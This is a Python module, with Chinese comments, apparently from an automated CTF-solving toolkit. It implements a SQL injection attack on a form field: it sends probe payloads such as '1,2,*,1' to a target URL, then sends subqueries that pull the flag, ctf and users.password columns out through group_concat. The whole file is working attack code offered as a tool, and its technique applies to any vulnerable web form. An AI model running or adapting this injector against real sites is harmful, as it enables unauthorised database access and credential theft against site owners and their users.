"""表单字段拼接型注入（EasySQL 类）：payload 形如 `1,2,*,1`，靠列数错位把查询结果带出来。"""
from __future__ import annotations

import re

from .util import Budget, Run, hit, say, step, trim, warn
from .web import Session


class FormSQL:
    def __init__(self, url: str, param: str = "query", method: str = "post",
                 budget: float = 120, out: Run | None = None, sess: Session | None = None):
        self.url = url
        self.param = param
        self.method = method.lower()
        self.bud = Budget(budget)
        self.run = out or Run("formsql")
        self.s = sess or Session(timeout=8)

    def send(self, value: str) -> str:
        r = (self.s.post(self.url, data={self.param: value}) if self.method == "post"
             else self.s.get(self.url, params={self.param: value}))
        self.run.harvest(r.text)
        return r.text

    def run_all(self) -> list[str]:
        step(f"表单拼接注入 {self.url}  参数 {self.param}  方法 {self.method}")
        base = self.send("1")
        say(f"  基线 {len(base)}B")
        probe = ["1,2", "1,2,3", "1,2,3,4", "*,1", "1,*", "1,2,*,1", "1,2,3,*,1", "0,1,2,3,4,5"]
        for pl in probe:
            if self.bud.over(2):
                break
            body = self.send(pl)
            if self.run.flags:
                hit(f"payload 直接带出 flag: {pl}")
                break
            if len(body) != len(base) or re.search(r"flag|ctf", body, re.I):
                say(f"  {pl} -> {len(body)}B  {trim(re.sub('<[^>]+>', ' ', body), 70)}")
        # 常见表名直取
        for t, c in (("flag", "flag"), ("flag", "value"), ("ctf", "flag"), ("users", "password")):
            if self.bud.over(2) or self.run.flags:
                break
            body = self.send(f"1,2,(select group_concat({c}) from {t}),1")
            self.run.harvest(body)
        self.run.report()
        return list(self.run.flags)
